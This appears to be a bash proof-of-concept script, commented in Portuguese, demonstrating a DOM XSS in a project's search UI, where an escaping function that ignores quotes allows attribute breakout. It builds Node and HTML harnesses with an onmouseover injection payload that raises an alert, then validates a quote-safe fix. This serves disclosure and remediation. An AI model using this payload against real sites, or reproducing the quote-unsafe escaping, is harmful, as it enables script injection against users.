#!/usr/bin/env bash
# =============================================================================
# SpecCompiler — PoC: client-side DOM XSS in the search UI (`search.js`)
# CWE-79 (advisory: 10-dom-xss-search)
#
# The search result markup is built by string concatenation into `innerHTML`;
# `escapeHtml` escapes & < > but NOT quotes, and the value sits in a quoted
# attribute -> attribute breakout. Proven with the REAL escapeHtml logic.
# Use ONLY in an authorized lab.
#
#   bash poc.sh
# =============================================================================
set -euo pipefail

WORK="${WORK:-$HOME/xss-domxss-poc}"
NODE="${NODE:-node}"
NO_OPEN="${NO_OPEN:-0}"
MARKER="${MARKER:-Poc-San-Script}"        # marcador do alert exibido no print do script

hr(){ printf '\n\033[1;36m== %s ==\033[0m\n' "$1"; }

hr "0. Contexto"
echo "advisory: 10-dom-xss-search · SpecCompiler @ 5a3129f04436922bed55624963f3fdf6e1f86afa"
if command -v "$NODE" >/dev/null 2>&1; then echo "node: $("$NODE" -v)"; else echo "node: (ausente — o passo 1 será pulado)"; fi

hr "1. Harness Node — breakout determinístico (usa a lógica real do escapeHtml)"
mkdir -p "$WORK/fb"; cd "$WORK/fb"
cat > sc10.js <<JS
// lógica REAL de search.js:682-686 (escapeHtml): textContent -> innerHTML, escapa & < >, NÃO aspas
function escapeHtml(str) {
  return String(str).replace(/&/g,'&amp;').replace(/\u00a0/g,'&nbsp;').replace(/</g,'&lt;').replace(/>/g,'&gt;');
}
const esc = escapeHtml;
// item.identifier = COALESCE(anchor,label,...) — float label NÃO slugificado
const payload = '" onmouseover="alert(\'$MARKER\')" x="';
const html = '<div class="search-result-item" data-doc="' + esc('srs') + '" data-id="' + esc(payload) + '">';
console.log('rendered =', html);
console.log('=> quebrou data-id e injetou onmouseover (DOM XSS).');
JS
if command -v "$NODE" >/dev/null 2>&1; then
  "$NODE" sc10.js
else
  echo "[skip] '$NODE' não encontrado — o breakout também é visível no passo 2 (Inspecionar elemento)."
fi

hr "2. Harness HTML — abrir no navegador (hover -> alert)"
cat > "$WORK/fb/domxss.html" <<HTML
<!doctype html>
<html><head><meta charset="utf-8"><title>DOM XSS PoC (search.js escapeHtml)</title></head>
<body style="font-family:sans-serif">
<h3>Passe o mouse no resultado abaixo &rarr; dispara alert('$MARKER')</h3>
<div id="results"></div>
<script>
  // lógica REAL de search.js:682-686
  function escapeHtml(str) { var div = document.createElement('div'); div.textContent = str; return div.innerHTML; }
  // search.js:287 — data-id = escapeHtml(item.identifier)
  var item = { spec_id: 'srs', identifier: '" onmouseover="alert(\'$MARKER\')" x="' };
  var html = '<div class="search-result-item" data-doc="' + escapeHtml(item.spec_id) +
             '" data-id="' + escapeHtml(item.identifier) + '">resultado (hover)</div>';
  document.getElementById('results').innerHTML = html;
</script>
</body></html>
HTML
URL="file://$WORK/fb/domxss.html"
echo "URL: $URL"
echo "Ao abrir, PASSE O MOUSE sobre o resultado para disparar o alert('$MARKER')."
opened=0
if [ "$NO_OPEN" = "1" ]; then
  echo "(NO_OPEN=1 — não abrindo automaticamente; abra a URL acima manualmente)"
else
  for b in firefox chromium google-chrome xdg-open; do
    if command -v "$b" >/dev/null 2>&1; then
      echo "abrindo com: $b"; "$b" "$URL" >/dev/null 2>&1 & opened=1; break
    fi
  done
  [ "$opened" = 1 ] || echo "(nenhum navegador encontrado — abra a URL acima manualmente)"
fi

hr "3. Validação da correção (escapeHtml quote-safe)"
if [ "${SKIP_FIX:-0}" = "1" ]; then
  echo "[skip] SKIP_FIX=1 — pulando a validação da correção."
elif ! command -v "$NODE" >/dev/null 2>&1; then
  echo "[skip] '$NODE' não encontrado — instale o Node ou pule este passo."
else
"$NODE" - <<'JS'
const vuln = s => String(s).replace(/&/g,'&amp;').replace(/</g,'&lt;').replace(/>/g,'&gt;');
const safe = s => String(s==null?'':s).replace(/&/g,'&amp;').replace(/</g,'&lt;').replace(/>/g,'&gt;').replace(/"/g,'&quot;').replace(/'/g,'&#39;');
const p = '" onmouseover="alert(1)" x="';
console.log("vuln:", '<div data-id="' + vuln(p) + '">');
console.log("safe:", '<div data-id="' + safe(p) + '">');
console.log((/data-id="[^"]*"[^ >]*on/.test('<div data-id="' + safe(p) + '">')) ? "[FAIL] ainda ha breakout" : "[PASS] breakout neutralizado");
JS
fi

hr "Done"
echo "Harness: $WORK/fb/sc10.js  e  $WORK/fb/domxss.html"
echo "Cleanup: rm -rf '$WORK'"
